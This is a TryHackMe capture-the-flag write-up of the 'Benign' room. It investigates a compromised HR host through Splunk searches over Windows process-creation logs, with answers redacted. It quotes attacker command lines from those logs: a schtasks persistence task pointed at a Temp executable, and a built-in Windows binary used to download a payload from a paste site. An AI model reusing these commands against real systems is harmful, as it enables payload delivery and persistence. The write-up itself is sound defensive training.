# Benign | TryHackMe Writeup

- **Author:** [n1cebot](https://github.com/n1cebot)
- **Platform:** TryHackMe
- **Difficulty:** Medium
- **OS:** Windows
- **Room:** [Benign](https://tryhackme.com/room/benign)
- **Category:** Log Analysis
- **Tools:** Splunk

## Scenario

> One of the client’s IDS indicated a potentially suspicious process execution indicating one of the hosts from the HR department was compromised. Some tools related to network information gathering / scheduled tasks were executed which confirmed the suspicion. Due to limited resources, we could only pull the process execution logs with Event ID: 4688 and ingested them into Splunk with the index `win_eventlogs` for further investigation.
>
> **About the Network Information**
>
> The network is divided into three logical segments. It will help in the investigation.
>
> IT Department
> - James
> - Moin
> - Katrina
>
> HR department
> - Haroon
> - Chris
> - Diana
>
> Marketing department
> - Bell
> - Amelia
> - Deepak

The whole room is a hunt in Splunk with nothing but process creation logs (Event ID 4688 is logged every time a new process starts). So everything comes down to who ran what, and with which command line.

## Questions

- **Q1.** How many logs are ingested from the month of March, 2022?
- **Q2.** Imposter Alert: There seems to be an imposter account observed in the logs, what is the name of that user?
- **Q3.** Which user from the HR department was observed to be running scheduled tasks?
- **Q4.** Which user from the HR department executed a system process (LOLBIN) to download a payload from a file-sharing host.
- **Q5.** To bypass the security controls, which system process (lolbin) was used to download a payload from the internet?
- **Q6.** What was the date that this binary was executed by the infected host?
- **Q7.** Which third-party site was accessed to download the malicious payload?
- **Q8.** What is the name of the file that was saved on the host machine from the C2 server during the post-exploitation phase?
- **Q9.** The suspicious file downloaded from the C2 server contained malicious content with the pattern `THM{..........}`; what is that pattern?
- **Q10.** What is the URL that the infected host connected to?

## Scoping the Data

First I limited the search to March 2022. I used the Date Range option in Splunk's time picker and set it between 03/01/2022 and 03/31/2022.

![Splunk time picker set to March 2022](images/splunk-time-range-march-2022.png)

Then I searched the whole index:

```spl
index=win_eventlogs
```

Splunk returned `[REDACTED]` (Q1) events for March 2022. I kept this time range for the rest of the investigation.

![Event count for March 2022](images/splunk-march-event-count.png)

## Hunting for the Imposter Account

To get a feel for who's in the logs, I counted events per user, so accounts with very few events would stand out right away.

```spl
index=win_eventlogs
| stats count by UserName
```

SYSTEM had the most events, and every regular account had over 1000. With the table sorted by count, the last row was an account with only one event. Its name looked almost like one of the real users from the scenario, but with one character swapped for a similar-looking one. A lookalike username that shows up only once is a pretty clear impersonation attempt, so that's the imposter: `[REDACTED]` (Q2).

![Event count per user](images/splunk-stats-by-username.png)

Since the account had just one event, I checked what it actually ran:

```spl
index=win_eventlogs UserName="[REDACTED]"
| table EventTime UserName ProcessName CommandLine
```

The only event was whoami.exe with `/USER /GROUPS` at 12:54:30 UTC. So whoever used this account was checking who they are and what groups they're in.

![Activity of the imposter account](images/splunk-imposter-account-activity.png)

## Scheduled Tasks from HR

The scenario mentioned scheduled tasks, so next I looked for schtasks.exe (the command-line tool for creating and managing scheduled tasks). ProcessName holds the full path, so I put a wildcard at the start.

```spl
index=win_eventlogs ProcessName="*schtasks.exe"
| stats count by UserName ProcessName
| sort - count
```

There were 87 events from four users. James, Moin and Katrina are all from IT, and each of them ran it 26-32 times. The fourth user was the only one from HR, with just a single run: `[REDACTED]` (Q3).

![schtasks.exe runs per user](images/splunk-schtasks-by-user.png)

An HR user running schtasks.exe once is odd, so I wanted to see what task was created:

```spl
index=win_eventlogs UserName="[REDACTED]" ProcessName="*schtasks.exe"
| table EventTime UserName ProcessName CommandLine
```

The command line was:

```
/create /tn OfficUpdater /tr "C:\Users\[REDACTED]\AppData\Local\Temp\update.exe" /sc onstart
```

`/sc onstart` makes the task run every time the system starts, so this is persistence: update.exe from the user's Temp folder starts together with the system, under a name that looks like an Office update (with a typo, "Offic"). The task was created at 14:23:40 UTC.

![Scheduled task created by the HR user](images/splunk-hr-scheduled-task-command.png)

## Payload Download with a LOLBin

The next questions were about an HR user who downloaded a payload with a LOLBin (Living Off the Land Binary, a legit Windows binary abused by an attacker). I started with a search for tools that are commonly used to download files from a remote host. I added CommandLine to `stats` so I could see the arguments, not just the process name.

```spl
index=win_eventlogs (ProcessName="*curl.exe" OR ProcessName="*powershell.exe" OR ProcessName="*[REDACTED]")
| stats count by UserName ProcessName CommandLine
```

The search returned 146 events grouped into 13 rows. Most of them were PowerShell runs by the three IT users (some with getuserlist.ps1 or provision.ps1) and Splunk's own splunk-powershell.exe. None of those came from an HR user, and none had a URL in the command line.

The row that caught my attention right away was the last one, with this command line:

```
[REDACTED] -urlcache -f - https://[REDACTED]/e4d11035 [REDACTED]
```

`-urlcache` together with `-f` makes the binary fetch the URL and save the result under the name given at the end. So a built-in Windows binary was used to pull a file from a suspicious-looking third-party site and save it on the host as an .exe.

This one row answered several questions at once:

- the user was `[REDACTED]` (Q4), who's on the HR list from the scenario,
- the LOLBin was `[REDACTED]` (Q5),
- the payload came from `[REDACTED]` (Q7),
- it was saved on the host as `[REDACTED]` (Q8),
- the full URL the host connected to was `[REDACTED]` (Q10).

![Search for common download tools](images/splunk-download-tools-search.png)

## Execution Date

To get the date of the download, I added the EventTime field to the previous search, so the timestamp showed up next to the event.

The event was logged on `[REDACTED]` (Q6) at 10:38:28 UTC.

![Download event with EventTime](images/splunk-download-event-time.png)

## Was the Payload Executed?

Next I checked if the downloaded file was ever run. If it was, its name should show up in a 4688 event:

```spl
index=win_eventlogs "*[REDACTED]*"
| table EventTime UserName ProcessName CommandLine
```

Only one event came back, and it was the download itself. So there's no trace in these logs of the downloaded file being run.

## Checking the Payload

One of the questions was about a THM{...} pattern inside the downloaded file. Only process logs were pulled from the host, so I didn't have the file itself. Instead, I opened the URL from the download command in a browser on my Kali VM.

It turned out to be a paste site, and the paste was called flag.txt. Its content was the pattern from the question: `[REDACTED]` (Q9).

![Content of the paste](images/paste-site-content.png)

## Timeline

All times are UTC, taken from EventTime. Day 0 is the day of the download.

- **Day 0, 10:38** - An HR user downloads a file from a paste site with a built-in Windows binary and saves it on the host as an .exe.
- **Day 1, 12:54** - The imposter account runs whoami /USER /GROUPS. This is its only event in March.
- **Day 2, 14:23** - Another HR user creates the OfficUpdater scheduled task, which runs update.exe from their Temp folder at every system start.

There's no event in the logs showing the downloaded .exe being run.

## Lessons learned

- Rare values in `stats count by` are a quick way to find outliers in a big set of logs.
- Next time I'd search CommandLine for `*http*` instead of guessing which tools could download something.
